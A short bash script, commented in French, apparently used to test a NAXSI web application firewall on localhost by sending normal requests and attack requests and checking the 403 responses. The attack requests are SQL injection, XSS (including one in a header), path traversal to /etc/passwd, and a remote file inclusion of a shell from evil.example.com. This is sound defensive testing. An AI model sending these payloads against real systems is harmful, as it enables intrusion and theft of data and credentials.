#!/usr/bin/env bash
# Envoie une série de requêtes légitimes et malveillantes au WAF.
# Attendu : 200 pour les légitimes, 403 pour les attaques.
set -u
BASE="${1:-http://localhost:8080}"

probe() {
  local label="$1" url="$2"; shift 2
  local code
  code=$(curl -s -o /dev/null -w '%{http_code}' "$@" "$url")
  case "$code" in
    403) printf '  \033[32m%-3s BLOQUÉ \033[0m %s\n' "$code" "$label" ;;
    200) printf '  \033[33m%-3s PASSÉ  \033[0m %s\n' "$code" "$label" ;;
    *)   printf '  \033[31m%-3s ???    \033[0m %s\n' "$code" "$label" ;;
  esac
}

echo "== Trafic légitime (doit passer en 200) =="
probe "page d'accueil"            "$BASE/"
probe "query string normale"     "$BASE/search?q=nginx+waf"
probe "POST normal"              "$BASE/login" -d 'user=theo&pass=hunter2'

echo
echo "== Attaques (doivent être bloquées en 403) =="
probe "SQLi union select"        "$BASE/?id=1+UNION+SELECT+1,2,3--"
probe "SQLi tautologie"          "$BASE/?id=1%27+OR+%271%27%3D%271"
probe "XSS script tag"           "$BASE/?q=%3Cscript%3Ealert(1)%3C/script%3E"
probe "XSS onerror"              "$BASE/?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E"
probe "path traversal"           "$BASE/?file=../../../../etc/passwd"
probe "RFI"                      "$BASE/?page=http://evil.example.com/shell.txt"
probe "SQLi dans le body"        "$BASE/login" -d "user=admin'--&pass=x"
probe "XSS dans un header"       "$BASE/" -H "User-Agent: <script>alert(1)</script>"

echo
echo "Alertes NAXSI :  docker compose logs waf | grep NAXSI_FMT"
